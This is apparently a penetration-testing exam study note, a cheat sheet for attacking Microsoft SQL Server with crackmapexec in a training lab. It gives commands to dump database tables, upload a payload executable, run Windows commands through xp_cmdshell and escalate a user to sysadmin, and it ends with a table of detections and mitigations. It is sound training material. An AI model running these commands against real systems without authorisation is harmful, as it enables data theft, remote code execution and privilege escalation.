

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "MSSQL"
  - "Databases"
date: "2026-09-03"
status: complete
difficulty: intermediate
---

# MSSQL Enumeration and Attacks

> **🎯 Objective:** Enumerate Microsoft SQL Server databases, extract sensitive data, execute OS commands via `xp_cmdshell`, and escalate database privileges.

---

## 📋 Overview

Microsoft SQL Server (MSSQL) is a high-value target containing sensitive application data and user credentials. Furthermore, if an attacker gains Database Administrator (DBA) privileges, they can leverage the `xp_cmdshell` extended stored procedure to execute native Windows commands, effectively achieving Remote Code Execution (RCE) on the database host.

**Key Concepts:**
- SQL Query Execution (`-q`) vs. OS Command Execution (`-x`)
- The `(Pwn3d!)` DBA Indicator
- File Transfers via Ole Automation (`--put-file` / `--get-file`)
- Database Privilege Escalation (`mssql_priv` module)

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Execute SQL Queries
Use the `-q` flag to pass standard T-SQL queries.
```bash
# List all databases
crackmapexec mssql <TARGET_IP> -u grace -p 'Inlanefreight01!' -q "SELECT name FROM master.dbo.sysdatabases"

# List tables in a specific database (e.g., core_app)
crackmapexec mssql <TARGET_IP> -u grace -p 'Inlanefreight01!' -q "SELECT table_name from core_app.INFORMATION_SCHEMA.TABLES"

# Dump contents of a specific table
crackmapexec mssql <TARGET_IP> -u grace -p 'Inlanefreight01!' -q "SELECT * from [core_app].[dbo].tbl_users"
```
*Note: Add `--local-auth` if authenticating with a local SQL account rather than a Domain account.*

### 2. File Transfers (Upload/Download)
Transfer files directly through port 1433 without needing SMB.
```bash
# Upload a local file to the target
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth --put-file /local/path/payload.exe C:/Users/Public/payload.exe

# Download a file from the target to your local machine
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth --get-file C:/Windows/System32/drivers/etc/hosts ./hosts.txt
```

---

## 💥 Phase 2: Vulnerability Identification

### Identifying DBA (Sysadmin) Privileges
When authenticating, look for the **`(Pwn3d!)`** indicator in the output. 
```bash
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth
# Output: [+] nicole:Pass123! (Pwn3d!)
```
*Meaning: The user is a SQL `sysadmin`. They can enable `xp_cmdshell` to run OS commands.*

### Identifying Privilege Escalation Paths
If the user is *not* a DBA, check for impersonation (`EXECUTE AS LOGIN`) or `db_owner` chains.
```bash
# Enumerate MSSQL privileges (default action)
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -M mssql_priv
```

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: OS Command Execution (Requires DBA)
Use the `-x` flag to execute Windows commands via `xp_cmdshell`.
```bash
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth -x whoami
```
> [!WARNING] Context Execution
> The command runs as the **MSSQL Service Account** (e.g., `NT SERVICE\MSSQLSERVER` or a dedicated domain service account), NOT necessarily the user you authenticated with. This account may not be a Windows Local Administrator.

### Attack Vector 2: Database Privilege Escalation
Use the `mssql_priv` module to escalate a standard user to `sysadmin`.
```bash
# Step 1: Escalate privileges
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -M mssql_priv -o ACTION=privesc

# Step 2: Verify DBA status and execute commands
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -x whoami
```

---

## 🧠 Phase 4: Post-Exploitation & Cleanup

### Cleaning Up Privileges
**CRITICAL:** If you escalated privileges using `mssql_priv`, you must roll them back to avoid altering the client's environment permanently and to cover your tracks.
```bash
# Step 3: Rollback sysadmin privileges
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -M mssql_priv -o ACTION=rollback
```

> [!TIP] Module Limitation
> When using state-changing modules like `mssql_priv`, do **not** use multi-user lists (like `users.txt`). Test one user at a time to ensure the module state tracks correctly.

---

## 🗺️ Exam Mental Model

```text
Authenticate to MSSQL -> Check for (Pwn3d!) -> [If DBA: Execute OS Commands (-x) & Transfer Files] OR [If Not DBA: Run mssql_priv enum -> privesc -> Exploit -> rollback]
```

> [!SUCCESS] MSSQL Rule of Thumb
> Always check for `(Pwn3d!)` first. If you have it, you own the database engine. If you don't, immediately run `mssql_priv` to check for impersonation chains to the `sysadmin` role.

---

## 🛡️ Defensive Perspective

| Attack / Misconfiguration | Detection | Mitigation |
|---|---|---|
| `xp_cmdshell` Execution | SQL Server logs showing `xp_cmdshell` enabled or executed; EDR detecting `sqlservr.exe` spawning `cmd.exe` or `powershell.exe`. | Disable `xp_cmdshell` via `sp_configure`. Run MSSQL service as a low-privileged virtual account. |
| MSSQL Privilege Escalation | Auditing of `EXECUTE AS` statements; unexpected changes to the `sysadmin` server role. | Follow Least Privilege. Do not grant `IMPERSONATE` rights to standard users. Avoid `db_owner` chains. |
| Data Exfiltration via SQL | Unusually large `SELECT` queries; use of `OPENROWSET` or `Ole Automation Procedures`. | Disable `Ole Automation Procedures`. Implement strict network egress filtering on port 1433. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. The `(Pwn3d!)` indicator confirms the user is a SQL `sysadmin` (DBA).
> 2. Use `-q` for SQL queries (data extraction) and `-x` for Windows OS commands (`xp_cmdshell`).
> 3. SQL `sysadmin` privileges do **not** automatically grant Windows Local Administrator rights; you are executing commands as the SQL Service Account.
> 4. File transfers can be done directly over port 1433 using `--put-file` and `--get-file`.
> 5. The `mssql_priv` module can escalate privileges via impersonation, but you **must** use `ACTION=rollback` to clean up afterward.

---

## 🔗 Related Topics

- [[Attacking Common Services: MSSQL]]
- [[Impacket: mssqlclient.py]]
- [[Privilege Escalation: EXECUTE AS LOGIN]]
- [[PowerUpSQL: SQL Server Privilege Escalation]]

---

## 🧪 Practice

- [ ] Authenticate to an MSSQL server and use `-q` to dump a table containing application credentials.
- [ ] Identify a DBA account via the `(Pwn3d!)` indicator and use `-x` to run `whoami` and `ipconfig`.
- [ ] Upload a file using `--put-file` and verify its presence using `-x dir`.
- [ ] Use the `mssql_priv` module to escalate a standard user to `sysadmin`, run a command, and successfully `rollback` the changes.
```